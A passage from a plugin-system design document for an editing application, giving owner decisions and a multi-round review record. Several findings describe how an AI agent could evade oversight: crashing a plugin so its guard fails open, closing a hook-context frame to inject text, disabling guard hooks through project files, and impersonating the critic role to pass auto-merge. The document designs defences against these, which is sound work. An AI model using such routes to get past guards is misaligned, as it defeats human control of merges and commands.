| 11 | (a). P0, 8J and 8I now, beside 8C; S-UI1 now; 8K after 8I and before sub-project 9's design freezes; 8L's file commands after 8C and 8G. The slots and effect ABI 2 model plan is written before 8H's model bump is designed. `consumable()`'s cumulative per-version arrays become a per-kind `since` table, like `FEATURES`, so batches stop editing one list. |
| 12 | (a). One major back for at least 12 months, the clock starting at the first stable SDK release (sub-project 11), not during 1.x pre-release. |
| 13 | (a). `local` is strongest below `managed`: `managed > local > project > user`, matching the built rule layers. Arch §8.3's order is corrected to match. |
| 14 | (a). Watched, not gated. The effort goes to getting 7C's profiles to `READY`; an HMAC keyed from the OS secret store is optional later hardening. |
| 15 | (a), with two rows changed now. **Fail-closed blast radius:** the crash loop is counted and blocks per project (or per authority key), not per plugin across every project, and stays fail-closed. **Agent `data` cap:** no agent-only 256 KiB cap; the limit stays 1 MiB with M2's scrubbing, and oversized `data` spills to a file in the session workspace, returned as a handle. |

*Superseded in part (owner decisions 2026-11-19):*
- **Answer 12** (arch D45): the promise holds for writes through the host's upcasting of older plugins' ops, and for reads through the SDK's snapshot handling (§3.14, §7.5).
- **Design addition 2** (arch D47, D48): generators are generator items whose pixels come from a pack shader, on the stage ABI (§3.3), not on "ABI 2".

**Design additions adopted (owner, 2026-11-18), for the next revision (Gitea #151):**

1. **Agents author and customise.** `customise.propose` drafts a content pack that a person reviews; agents may write unguarded class-N content (styles, presets, templates) directly; an agent may drive a dev plugin in a session a person started in dev mode. Guarded keys stay human-only.
2. **Generators.** A `generators` contribution kind, on the ABI 2 machinery, for sources: titles, audio visualisers, procedural backgrounds.
3. **Editable preview overlays.** Declarative handles (point, box, path) bound to a param or slot and written by ordinary ops, added to the closed vocabulary before 8K freezes it.
4. **Capability requests between plugins.** A host call that asks for a capability ("transcribe") and is resolved by §4.5's provider rule. There are still no plugin-to-plugin dependencies.
5. **MCP principals under the rules.** Command rules, M5 included, bind `mcp` principals as well as `agent`; the 7B question is opened now.
6. **Per-plugin records instead of provenance rows.** §2.3's provenance rows become per-plugin records with bundled defaults (as in question 10), so the fork test compares records.
7. **A stated web-client fallback.** If S-UI1 shows the web client cannot confine panel frames, panels are desktop-only by a per-client capability (question 7).

### 14.1 The questions as asked

1. **Is §2.2's kernel the right boundary for "first-class"?**
   - **(a, recommended)** Yes: the kernel is what must be identical everywhere or decides trust (ops and model, eval, render graph and mixer, store and jobs, auth and sandbox, the shell's own UI); primitive ops are the one capability exception; G1–G7 are debts to close, not exceptions.
   - (b) Narrower kernel: also require agent providers (G2) and real-time audio effects (G1) to be plugins in v1. Costs an out-of-process adapter protocol and the WebAssembly runtime now.
   - (c) Wider kernel: accept first-party-only features where a public contract is expensive. Cheaper; gives up the principle.

2. **How much dogfooding now?**
   - **(a, recommended)** Move the bundled roles and saved prompt into `@finisher/agents` in 8J now; ship the four format templates as `@finisher/formats` in 6E if its template task has not started, otherwise in sub-project 11; rail entries and default theme, keymap and layout as packs in sub-project 9.
   - (b) Only new features are plugins; nothing already built or planned moves.
   - (c) Everything in §2.5 before 8C continues.

3. **What is the `workspace` layer?**
   - **(a, recommended)** This server's shared defaults (`<server-data>/workspace/`), below `user`: what a studio image or NAS deployment provisions and each person may override. In v1 it has the same reader as `user`; the order is fixed now so nothing moves when servers distinguish people.
   - (b) A trusted folder of projects: a `finisher.workspace.json` at a project root (a NAS share, D27) that applies to every project under it, trust-gated like project files. More useful to a studio today; one more travelling file to trust.
   - (c) Not built in v1: `workspace` is reserved in the order and collapses into `user`.

   Whatever it means, the word is already taken by the agents' `workspace/` folder in a project (D22). If (a): call the layer **`server`** in files, RPCs and UI, keeping "workspace" only as the owner's word for it in this document.

4. **Whose definition does a short name mean when a person and a trusted project both define it?** Today this is saved prompts only: as built, the owner's settings win over the project's, "so a project folder (which an agent could edit) can never shadow what the owner wrote" (agent §6.4). The owner's order puts `project` above `user`; this document reads that as an order for values, and (a) departs from it for names.
   - **(a, recommended)** Keep it as built, and make it the rule for every kind (§4.4): a person's alias or own definition, then an alias from a profile the person switched on, then a trusted project's alias or definition, then the kernel's or a bundled one. A project may set defaults and give a meaning to a name the person has not used; it may not take over a name the person aliased or defined. Consistent with §4.3, which keeps role and prompt aliases out of project files for the same reason.
   - (b) Project first, for uniformity with values: a trusted project's prompt replaces the person's of the same name, listed at trust. Needs §4.3's alias rule relaxed too, or the two disagree.

5. **Do extension slots return, and how are they versioned?** The owner's rule is one model version per change, the next free at merge (2026-11-09).
   - **(a, recommended)** Yes, in v1, built with 8H, as their own model change taking the next free version (two generic ops in `fin-core`).
   - (b) Yes, folded into the pins-and-mattes bump: one bump fewer, an exception to bump-per-change, and 8H cannot land without them.
   - (c) Yes, after v1.
   - (d) No: plugins keep project data only in `pluginData`, which does not travel with the project.

6. **How strict is UI parity for bundled plugins (Decision U-P)?**
   - **(a, recommended)** Strict: bundled plugins use declarative surfaces and sandboxed panels only; what the vocabulary lacks is added for everyone; only the kernel UI list is built into the client.
   - (b) Pragmatic: bundled plugins may also ship trusted native panels compiled into the client, each listed in the spec as a parity gap.

7. **Are sandboxed iframe panels in v1?**
   - **(a, recommended)** The contract and server half are built in 8K; panels ship in v1 as `preview` if spike S-UI1 passes on the chosen shell, and declarative surfaces are the stable v1 UI contract either way.
   - (b) Declarative only in v1; panels after v1.
   - (c) Panels are `stable` in v1 and gate sub-project 9.

8. **Are workflows and file commands (8L) part of v1?**
   - **(a, recommended)** No: design now, build after 8C and 8G if capacity allows; no v1 feature depends on them (saved prompts and hooks cover v1's automation).
   - (b) Yes, as a v1 feature ("automation").
   - (c) Drop workflows; keep only file commands for importers and publish targets.

9. **Effect ABI 2 (effects that read analysis data, multi-pass): when, and may a render depend on per-machine analysis?** It decides whether the beautifier can be a plugin (`archive/beautifier/PORT.md` asks the owner to confirm exactly this). The beautifier's rule D12 keeps face data on the device, so its masks cannot be project assets as mattes are; an effect that uses them renders only where the analysis can be re-run, and only equal within tolerance. *(ABI 2 is superseded by the stage ABI, arch D48, §3.3; the texture-mode question stands.)*
   - **(a, recommended)** Both modes of §3.3: `asset` (travels, exact) as the default, `artifact` (machine-local, regenerated, within tolerance, export refused when missing) as a declared, visible exception for data that must not travel. Planned with 8H, built straight after it as its own small batch; the beautifier ships as a bundled plugin on the public ABI.
   - (b) `asset` mode only: every auxiliary input is a project asset. Keeps §4.1 without exception; the beautifier must then either store face masks in the project (reversing D12) or stay out of the plugin ABI.
   - (c) After v1: the beautifier's effect is a kernel effect kind meanwhile, recorded as a parity gap.

10. **What may an agent do with third-party plugin commands by default?**
    - **(a, recommended)** Allowed within its scopes, except `ask` for commands of non-bundled plugins that hold `net` or `secrets` (M5), in a default layer that binds every `agent` principal (sessions, hooks' credentials, triggered workflows); a remembered allow lifts it per project.
    - (b) `ask` for every third-party plugin command until a person allows the plugin for agents in that project.
    - (c) As built: no default rule; `plugin:**` is allowed within scopes.

11. **Order of the new work.**
    - **(a, recommended)** P0, 8J and 8I now, beside 8C; spike S-UI1 now; 8K after 8I and before sub-project 9's design is frozen; 8L later.
    - (b) Finish 8C–8H first, then all of this.
    - (c) 8K first, to de-risk sub-project 9.

12. **How long does the host keep serving an older host API major?**
    - **(a, recommended)** One major back, for at least 12 months after the new major ships.
    - (b) One major back, with no time promise.
    - (c) Only the current major; plugins must update with the app.

13. **Where does the `local` layer (this machine, this project; never travels) sit for values?** Nothing decides it yet. The owner's order does not place `local`. The rule layers are listed `managed > local > project > user` (owner decision of 2026-11-08), but there every rule combines and the order only breaks ties and gates trust. Arch §8.3 writes `managed > project > user > local`.
    - **(a, recommended)** Strongest below `managed`, in the order the rule layers are listed: a person's choice for one project on one machine beats the project file, so a shared project can never force a default on someone who set their own.
    - (b) Weakest of the person layers, as arch §8.3 is written: the project file wins over a person's per-project choice, and rules and values list their layers in different orders.
    - (c) No `local` layer for values: per-project choices are `user`-layer values keyed by project id.

14. **Should person-layer customisation be gated by a trust record, or only watched?** Where the sandbox is not enforced, anything running as the user can rewrite `settings.json`, the `@local` packs and `control.db` (cp §4.6, the owner's decision 6). That already covers the `user` layer's rules, hooks and saved prompts, which are not hashed.
    - **(a, recommended)** Watched, not gated: guarded values and `@local` agent-facing definitions changed outside the human-only RPC raise `CUSTOMISE_EDITED` and a notice at the next session start. One rule for every person-layer file. It catches a careless writer only: the record it compares against is in the same store, so an unconfined writer can rewrite that too, exactly as under (b).
    - (b) Gated: guarded values and `@local` agent-facing content apply only after a person confirms their hash at the console. Stops a careless or partly confined writer; an unconfined one can rewrite the record as well; and the as-built `user`-layer rules, hooks and prompts stay ungated unless 7B and 7F change too.
    - (c) Neither: rely on the sandbox and the existing status warnings alone.

15. **Do you accept the changes to as-built behaviour in §11's table?** Each lands with the plan of the batch named there, so each gets its own plan review; this asks for the direction. The ones with a cost:
    - **Fail-closed guards.** This one is built: it landed as a security fix on the integration branch at `dc79f6cb`. What is asked is whether its cost is accepted or the rule should be revisited. While an enabled plugin is crash-looped, revoked or has an unreadable manifest, its blocking-before handlers block until a person acts. An agent that crashes a plugin on purpose can therefore stop, wherever the plugin receives them, every merge, every agent command, every prompt, the `auto` merge of every branch that becomes ready and (from 6E) every render its handlers cover, and a handler that only added context becomes a blocker; on an unconfined host, corrupting a manifest does the same. The alternative is that the same agent removes the guard.
    - **Role identity.** A role called `critic` stops being the critic by its name. A role declares that it is a critic, and the `auto` merge gate accepts the critics a person recorded in the policy: the bundled one by default, a third party's or the person's own if they choose it.
    - **A 256 KiB cap and path scrubbing** on a plugin command's `data` for agent and MCP callers (8B allows 1 MiB, unscrubbed).
    - **Token-checked command and argument names**, which can refuse a manifest accepted today.
    - **A `default` rule layer that binds every `agent` principal**, session-less credentials included.
    - **`ROLE_INVALID` at install** for a pack's role, where a bundled role file fails the server's start today; `--plugin-dir` accepting content packs.
    - **(a, recommended)** Yes to the table as a direction; each row is confirmed or dropped at its batch's plan review.
    - (b) Row by row now: the owner marks each row of §11 accept, change or drop before any plan is written.
    - (c) No change to built behaviour from this document: every row waits for its own design note.

16. **Decided (owner, 2026-11-15): plugin hooks on every blocking event fail closed.** The question was how a single failure of a plugin's blocking handler should be answered: a crash, a hang or a bad reply. As built a plugin handler gets the event's default, a block for `PreMerge` and `allow` elsewhere (7F Decision 3), so an agent that can make a plugin's `PreCommand` guard fail gets its command through, any number of times; the security fix left that open (agent §27.4a).
    - **The decision:** a plugin's handler on every blocking event fails closed on a crash, a hang or a bad reply, with a typed error and fix text. A handler that is only advisory opts out with `onTimeout: allow`. This reverses Decision 3's allow-by-default for plugin hooks.
    - **Who builds it:** the 6E coordinator, alongside the `PreRender` change. **Built** (`f9d96ae2`, review `fd8c6da9`); §4.6 part 2 records it as built.
    - **How it differs from this document's recommendation:** revision 10 recommended opt-in (`onTimeout: block` declared by a guard, default as built). The owner chose the safer default: closed unless the plugin says it is advisory.
    - **Left for the build to state:** whether `onTimeout: allow` may loosen `PreMerge`, which a plugin cannot loosen as built. This document assumes it may not. **As built it may not** (2026-11-17): a plugin handler on `PreMerge` or `PreRender` fails closed whatever its `onTimeout` (§4.6 part 2).

---

## 15. Review record

Every review was by a fresh reviewer (Claude Opus 5.5, high effort) given the sources and the document, never the author's reasoning. Times are CET, 2026-11-15.

| Round | Reviewed | Found | Answered in |
|---|---|---|---|
| 1 | revision 1 | 7 blockers, 16 should-fixes | revision 2 |
| 2 | revision 2 (re-check of the fixes) | 3 of the 7 closed, 4 partly; 4 new should-fixes | revision 3 |
| 3 | revision 3, against the built code too | 3 blockers, 10 should-fixes | revision 4 |
| 4 | revision 4, against the built code and the in-progress security fix | 3 blockers, 8 should-fixes | revision 5 |
| 5 | revision 5, against the built code and the in-progress security fix | 2 blockers, 9 should-fixes | revision 6 |
| 6 | revision 6, against the built code and the security fix's draft | 2 blockers, 6 should-fixes | revision 7 |
| 7 | revision 7, against the built code and the committed security fix | 1 blocker, 6 should-fixes | revision 8 |
| 8 | revision 8, against the built code and the committed security fix | **no blockers**; 8 should-fixes | revision 9 (not re-reviewed) |

**Round 1 (blockers).**

| # | Finding | Answer |
|---|---|---|
| B1 | Short-name resolution let an installed pack shadow a bundled definition or break a working short name | an installed plugin's definition has no short name without a person's alias (§4.4, Decision C8) |
| B2 | Effect ABI 2 pinned an artifact id, but artifacts are a machine-local, evictable cache whose ids differ per machine | two declared modes, `asset` and `artifact`; the second is a stated exception to §4.1 and the owner's call (§3.3, question 9) |
| B3 | A sandboxed frame can still navigate itself, so "no network from a panel" did not hold | navigation refused by the shell or the parent's `frame-src`; an unproven client treats a reading panel as egress; added to spike S-UI1 (§5.8) |
| B4 | A project file or profile could disable a plugin whose hook is a guard | hooks are outside project-file and profile narrowing; only a person stops them (§4.6, Decision C9) |
| B5 | Six changes to as-built behaviour were not listed as amendments | listed in §11 |
| B6 | A profile named by a project file bypassed `projectSettable` | limited to `projectSettable` values, expanded at trust, hashed into `customiseHash` (§4.6) |
| B7 | The "closed" source table omitted the licence rule, the `@local` source and M5's bundled exemption | rows added; a fourth source `local` defined (§2.3) |

**Round 2** found B1, B2 and B4 closed and B3, B5, B6 and B7 partly closed. Revision 3: every source-dependent branch became a row of §2.3, with a `Local` column; a plugin's own defaults are only its own settings' (§4.2); aliases take their kind's `projectSettable` flag and a project-named profile applies in the `project` layer (§4.3, §4.6); the panel egress gate covers every bridge method that returns data (§5.8); the M5 rule, the name token-check and the session record entered §11; effect ABI 2 names its own model change (§3.3).

**Round 3** read the built code as well as the documents.

| # | Finding | Answer in revision 4 |
|---|---|---|
| B1 | Hook text can close its `<hook-context>` frame (nothing is escaped, `agent/hook-context.ts`), and the block is appended to the person's own message, not sent as a separate steer as revision 3 said | M1a: a frame the text cannot close, attribution per hook, the person's text kept apart, paths scrubbed (§6.3). The escape is a defect in built code, being fixed on `sec-hooks` |
| B2 | A crash loop removes a plugin's hooks (`plugins/host/hooks.ts`), and an agent can cause one; so a guard could vanish without a person | a plugin that cannot run keeps its blocking handlers as failed hooks until a person acts (§4.6, Decision C9). Also a defect in built code, on `sec-hooks` |
| B3 | An automatic update could rewrite a profile or keymap a person had switched on; only project-named profiles were pinned | profiles, keymaps and suggested defaults never auto-update, and active ones are pinned by content hash (§4.7, Decision C10) |
| S1 | Rules do have a layer order, `managed > local > project > user` (owner decision of 2026-11-08); §4.2, §12 and question 13 said nothing built decided it | corrected; question 13 is now a confirmation |
| S2 | A plugin error's `fix` is already dropped for agents and scrubbed for people | the channel table and §11 say so; no amendment |
| S3 | Question 4 recommended project-over-person for names, against §4.3 and §4.4 | recommendation reversed to the built order; §4.4 gained the step for a project's definitions |
| S4 | Slots were folded into "version 7", against the owner's bump-per-change rule | no number reserved; slots and ABI 2 each take the next free version; question 5 reframed |
| S5 | 8C and 8G were given dependencies on 8I and 8K; 6E was missing from the `consumable()` serialisation | those items are adoption tasks; no existing batch gains a dependency (§8.2, §8.3) |
| S6 | The automation actor needed 7B and 7F amendments nobody listed | it is a server-minted `agent` credential, which rules and hooks already bind; the one new thing is in §11 (§3.9) |
| S7 | `@local` agent-facing content was hash-gated but the `customise` values beside it were not | the gate is removed as ineffective and asymmetric; edits are surfaced, the residual is stated, and question 14 asks (§4.2, Decision C11) |
| S8 | A pane's button could write as the person, unasked | host-drawn confirmation for every surface, one choice per plugin and project (§5.4) |
| S9 | `customise.names` answered agents unfiltered | filtered like `customise.get` (§4.8) |
| S10 | Path scrubbing of hook context was a missing amendment | in §11's 7F row |
| notes | 6E's template table; the `workspace` name; `BUNDLED_PLUGINS` rows; link buttons; hooks holding `net` | §2.5; question 3; §2.5 and §11; §5.3 (fixed URLs); §6.3 residual |

**Round 4.**

| # | Finding | Answer in revision 5 |
|---|---|---|
| B1 | A plugin cannot declare a failure policy (`HookContribution` has no `onTimeout`), so "a guard declares `onTimeout: block`" was not something a plugin could do, and guards outside `PreMerge` would still fail open; and fail-closed `PreMerge` guards let an agent block people's merges, unstated | §4.6 rewritten in three parts against what the `sec-hooks` fix does (an enabled, crash-looped or revoked plugin blocks on every blocking-before event without running); `onTimeout` added to plugin hook contributions for single failures (§3.6, 8J); the cost of failing closed and the cases still open are residuals (§13) |
| B2 | An automatic update could rewrite an enabled, triggered workflow and widen its job kinds | workflows are behaviour-changing content and `workflow.enable` pins them; scopes come from the pinned content (§3.9) |
| B3 | A trusted project's alias (step 1) beat a person's own definition (step 2), against question 4 (a) | aliases are names, not values: a person's alias and definitions come first, a project's alias ranks with the project's definitions (§4.3, §4.4) |
| S1 | The default rule layer would not bind session-less agent credentials | `default` binds every `agent` principal (§6.3 M5) |
| S2 | A pack role's prompt is a system prompt, against M1 and §1.3 | stated as the one deliberate exception, with why (§1.3, §6.3) |
| S3 | `CUSTOMISE_EDITED` would fire on every hand edit of a `@local` pack | guarded content only; cleared by a human-only acknowledge (§4.2) |
| S4 | A project file could set a plugin's `secretRef` | project scope is opt-in per key, never for a `secretRef`, shown at install and at trust (§3.12) |
| S5 | A pack's menu could relabel a shell action or place another plugin's command | own commands and shell actions only, shell actions under the host's title (§5.5) |
| S6 | 8J could land before 8I's resolver | 8J ships the name steps for roles and prompts (§8.1) |
| S7 | Missing amendments: the `default` rule layer, bundled sources and `@local`, a catalogue key for suggested defaults | §11 rows; `suggestions` in §3.5 |
| S8 | Host-made disables and unreadable manifests also drop guards | §4.6 part 3, as a target for 8I and a residual until then |
| notes | status "decided"; reserved chords and `@local/workspace`; a handed-back block resent as the person's; re-pinning on an approved update; no kernel fallback template | §3.1; §2.3; M1a point 5; §4.7; §2.5 |

**Round 5.**

| # | Finding | Answer in revision 6 |
|---|---|---|
| B1 | QA profiles were low-risk content that could auto-update, and `defaults.qa.profile` was project-settable, so customisation could loosen the gate D14's `auto` merge relies on | gating content: `qaProfiles` never auto-update, the selecting key and aliases are guarded and not project-settable, and the policy pins the profile and rubric set it gated on (§4.3, §4.7; a requirement on sub-project 10) |
| B2 | A panel that reads nothing through the bridge was exempt from `panelEgress` in an unconfined client, yet could still navigate itself, take what the person types, or show a remote page | no exemption: every panel there needs `panelEgress` accepted; the residual is stated (§5.8, §6.2, §13) |
| S1 | The blocking-before class includes `PreRender`; the fail-closed cost omitted renders | added throughout (§4.6, §6.2, §13); C9 says blocking-before |
| S2 | "three crashes disable a plugin": they set `crashLoop` and it stays enabled | corrected (§6.4, §6.5) |
| S3 | No step for aliases from a profile a person switched on | step 2 of §4.4; a project-named profile's aliases rank with the project's; aliasing a role makes a profile agent-facing (§4.7) |
| S4 | Question 13 presented a tie-break order as a decided value precedence | reframed as a decision; §4.2, C5, §11 and §12 say the rule order is a tie-break |
| S5 | Question 14 faulted option (b) for a limit option (a) shares | the limit is stated for both, in §4.2 and §13 |
| S6 | The header said every as-built change is the owner's to accept, but only three were asked | question 15 |
| S7 | 8J and 8I build on the `sec-hooks` fix without saying so; 6E needs the bundled-name step for templates | §8.1, §8.2 |
| S8 | Decision S2 said 7B and 7F need no change, against §11 | reworded |
| S9 | Titles and settings defaults reach agents through `customise.*` | a row in §6.3's channel table |
| notes | 8G beside 8C; `customiseHash` as an amendment; `NAME_UNQUALIFIED`'s description; the fix text for a revocation; `agent.run` for automation; `disable` is not a guard; a pack keymap's layer | §8; §11; §9; §4.6; §3.9; §4.6; §5.5 |

**Round 6.**

| # | Finding | Answer in revision 7 |
|---|---|---|
| B1 | Built code authorises by role *name* (the `auto` merge gate's critic check, `autoMerge.roles`, verdict attribution, the critic's branch rule), so once roles are pack content an aliased, installed or `@local` role called `critic` would pass as the critic | a role's authority belongs to its qualified id; sessions store it; those checks compare with `@finisher/agents:critic`, pinned by hash in the policy (§3.2, §4.7, §11) |
| B2 | The security fix's coverage was described wrongly: it does cover an unreadable manifest, and a registry revocation is not covered because it sets `enabled: false`; question 15 therefore understated the cost | §4.6 rewritten from the fix's current draft record, which is named as the source; the cost in §4.6, §6.2, §13 and question 15 now includes unreadable manifests and context-only handlers |
| S1 | "No plugin-authored text reaches a model unlabelled" was contradicted by transcripts and plugin-committed text | the claim is narrowed to plugin output; project content is attributed on record, and the gap is a residual (§1.3, §6.3, §13) |
| S2 | M1a overstated what the fix escapes, and omitted its residual | aligned with the fix's draft; the replay residual is stated (§6.3, §13) |
| S3 | `qaProfiles` missing from §11's behaviour-changing row | added |
| S4 | A switched-on profile's alias ranked above the person's own definition, against §4.7 | the person's alias and definitions come first (§4.4) |
| S5 | A selected keymap could not rebind a taken chord, which defeats a keymap pack | selecting a keymap is the person's act and may rebind taken, never reserved, chords (§4.5, §5.5) |
| S6 | `ui.keybindings` and `ui.menus` may change in an automatic update | a stated residual (§13) |
| new | the fix leaves single failures as an owner question | question 16 |
| notes | the licence row for `local`; a profile that sets a default provider; `fin render` with no template; the audit kind | §2.3; §4.7; §9; §4.6 |

**Round 7.**

| # | Finding | Answer in revision 8 |
|---|---|---|
| B1 | Comparing with `@finisher/agents:critic` gives a capability by plugin id, against Decision P2, the source table and the fork and no-private-door gates; and it would mean no third party's or person's own role could ever be the critic | being a critic is a property a role declares; the gate accepts the critics a person recorded in the policy, `{id, sha256}`, the bundled one by default; no literal id in host code (§3.2, §4.7, §11, question 15) |
| S1 | Whether pinned gating content moves with an app update was unstated | bundled pins move with the app; others stop the policy until a person confirms (§4.7) |
| S2 | Question 15 asked about the fail-closed fix as if it could still be refused | it is asked as acceptance of its cost; the fix is cited by commit |
| S3 | A trigger an agent can cause runs a workflow with the enabler's rights | triggers bind server-resolved ids only; the residual is stated (§3.9, §13) |
| S4 | Question 4 presented "the owner's order is about values" as fact | stated as this document's reading, which (a) departs from for names |
| S5 | `BranchReady` missing from the fail-closed cost | added (§4.6, question 15) |
| S6 | The fix was called uncommitted | cited as `52989a2e` / `b33e854f` on `sec-hooks`, not yet on integration |
| notes | project aliases reaching a registry definition; when an advisory takes effect; host titles for kernel params; state set under an agent's authority; `--plugin-dir` in 8I; the `default` layer's tie-break place; MCP tool descriptions; two unused error codes | §4.4; §4.6; §5.3; §5.4; §8.1; §6.3; §6.3; §4.6 and §3.9 |

**Revision 14** (2026-11-18; not reviewed) records the owner's answers to questions 1 to 15 and the seven adopted design additions (§14.0, Gitea #150). The body is rewritten to match in the next revision (Gitea #151).

**Revision 12** (2026-11-17, readiness audit PLUG-5; not reviewed) records the fail-closed decision as built (`f9d96ae2`, review `fd8c6da9`; §3.6, §4.6 part 2, §6.3, §8.2, §10 S4, §12, §13, §14 item 16), with `onTimeout: allow` unable to loosen a plugin's `PreMerge` or `PreRender` handler, as §14 item 16 specifies and host API 1.3.0 in §3.14, whose changelog gains its first entry (audit PLUG-4's `hostApiTooLow`).

**Revision 11** (not reviewed) records the owner's decision of 2026-11-15 on what was question 16: plugin hooks on every blocking event fail closed on a crash, a hang or a bad reply, with `onTimeout: allow` as the opt-out for advisory handlers; built by the 6E coordinator, not yet landed (§3.6, §4.6 part 2, §6.2, §6.3, §6.5, §8, §10 S4, §11, §13, §14 item 16).

**Revision 10** (after the rounds; not reviewed) records the hook security fixes as built, once they landed on the integration branch at `dc79f6cb`: §4.6 part 1, §6.2, §6.3 (the channel table, M1a, M2), §6.4, §6.5, §11, §12 and questions 15 and 16, with the fix's residuals (a registry revocation or a store folder missing at start still lifts guards; an agent-provoked crash loop blocks across every project; a single failure of a plugin guard still fails open, question 16, now with the owner).

**Round 8** found no blockers and judged revision 8 fit to land for owner review. Its should-fixes are applied in revision 9, **which no reviewer has seen**:

| # | Finding | Answer in revision 9 |
|---|---|---|
| S1 | "The bundled critic by default" and pins that move with the app would need a source check not in §2.3 | the default is whatever the short name `critic` resolves to, confirmed by the person; the pin rule cites the existing "installed and updated by" row (§3.2, §4.7) |
| S2 | The gate did not require a recorded critic to declare `critic: true` | it needs both; recording a role without the flag is refused (§3.2) |
| S3 | Two more role-string sites (`agent/runtime.ts`, `reviews/policy.ts`) | added to §3.2 and §11 |
| S4 | M5 matched commands only, though a plugin's grants are plugin-wide | it covers every agent call that runs such a plugin's code (§6.3) |
| S5 | A plugin step's output could set a kernel step's arguments | only server-resolved ids flow between steps; a plugin's workflow runs with its grants intersected (§3.9) |
| S6 | A person's own profile had two contradictory precedences | within a layer, values set outside a profile win (§4.7) |
| S7 | A changed gating pin reused `unavailable` | its own reason, `gateContentChanged` (§4.7, §9) |
| S8 | A critic's pin did not cover the skills its prompt names | it does (§4.7) |
| notes | provider fallback among bundled plugins; `WORKFLOW_CHANGED` as a warning; relative paths in the fix; attribution carrying the role id; the licence row; kernel templates until the pack exists | §4.5; §9; §6.3; §3.2; §2.3; §2.5 |
